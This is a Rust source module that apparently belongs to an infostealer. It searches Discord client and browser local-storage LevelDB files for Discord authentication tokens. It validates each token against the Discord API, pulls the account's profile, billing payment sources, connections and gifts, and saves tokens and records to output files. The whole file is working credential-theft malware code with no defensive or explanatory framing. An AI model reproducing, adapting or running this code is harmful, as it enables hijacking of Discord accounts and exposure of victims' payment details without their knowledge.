//! Discord tokens: scan LevelDB stores, validate and enrich via the API.

use std::path::Path;

use crate::paths;
use crate::util;

const API: &str = "https://discord.com/api/v9";

fn app_dirs() -> Vec<std::path::PathBuf> {
    let roaming = paths::appdata();
    let local = paths::localappdata();
    [
        roaming.join("discord"),
        roaming.join("discordcanary"),
        roaming.join("discordptb"),
        roaming.join("Lightcord"),
        local.join("Discord"),
    ]
    .into_iter()
    .filter(|p| p.is_dir())
    .collect()
}

fn browser_dirs() -> Vec<std::path::PathBuf> {
    let local = paths::localappdata();
    let roaming = paths::appdata();
    [
        local.join("Google\\Chrome\\User Data"),
        local.join("Microsoft\\Edge\\User Data"),
        local.join("BraveSoftware\\Brave-Browser\\User Data"),
        local.join("Vivaldi\\User Data"),
        roaming.join("Opera Software\\Opera Stable"),
        roaming.join("Opera Software\\Opera GX Stable"),
    ]
    .into_iter()
    .filter(|p| p.is_dir())
    .collect()
}

fn walk_leveldb(base: &Path, out: &mut Vec<std::path::PathBuf>) {
    let Ok(entries) = std::fs::read_dir(base) else { return };
    for entry in entries.flatten() {
        let path = entry.path();
        if path.is_dir() {
            walk_leveldb(&path, out);
        } else if path
            .file_name()
            .map(|n| {
                let n = n.to_string_lossy().to_lowercase();
                n.ends_with(".ldb") || n.ends_with(".log")
            })
            .unwrap_or(false)
        {
            out.push(path);
        }
    }
}

fn looks_like_token(part: &str) -> bool {
    let bytes = part.as_bytes();
    if part.starts_with("mfa.") {
        return part.len() > 84;
    }
    let segments: Vec<&str> = part.split('.').collect();
    if segments.len() != 3 {
        return false;
    }
    segments[0].len() >= 24
        && segments[1].len() == 6
        && segments[2].len() >= 27
        && bytes.iter().all(|b| b.is_ascii_alphanumeric() || *b == b'.' || *b == b'-' || *b == b'_')
}

fn find_tokens() -> Vec<String> {
    let mut files = Vec::new();
    for dir in app_dirs().into_iter().chain(browser_dirs()) {
        walk_leveldb(&dir, &mut files);
        walk_leveldb(&dir.join("Local Storage\\leveldb"), &mut files);
    }
    let mut tokens: Vec<String> = Vec::new();
    for file in files {
        let Ok(text) = std::fs::read_to_string(&file) else { continue };
        for candidate in text.split(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_'))) {
            if candidate.len() >= 30 && looks_like_token(candidate) && !tokens.iter().any(|t| t == candidate) {
                tokens.push(candidate.to_string());
            }
        }
    }
    tokens
}

fn api(token: &str, endpoint: &str) -> Option<serde_json::Value> {
    let response = ureq::get(&format!("{API}{endpoint}"))
        .set("Authorization", token)
        .set("User-Agent", "Mozilla/5.0")
        .call()
        .ok()?;
    response.into_json().ok()
}

pub fn extract(out_dir: &Path) -> usize {
    let mut records: Vec<String> = Vec::new();
    let mut tokens: Vec<String> = Vec::new();
    for token in find_tokens() {
        let Some(me) = api(&token, "/users/@me") else { continue };
        let mut record = serde_json::Map::new();
        record.insert("token".into(), token.clone().into());
        record.insert("account".into(), me);
        for (key, endpoint) in [
            ("billing", "/users/@me/billing/payment-sources"),
            ("connections", "/users/@me/connections"),
            ("gifts", "/users/@me/gifts"),
        ] {
            if let Some(value) = api(&token, endpoint) {
                record.insert(key.into(), value);
            }
        }
        records.push(serde_json::Value::Object(record).to_string());
        tokens.push(token);
    }
    if records.is_empty() {
        return 0;
    }
    let _ = util::mkdir(out_dir);
    let _ = std::fs::write(out_dir.join("tokens.json"), format!("[{}]", records.join(",\n")));
    let _ = std::fs::write(out_dir.join("tokens.txt"), tokens.join("\n") + "\n");
    records.len()
}
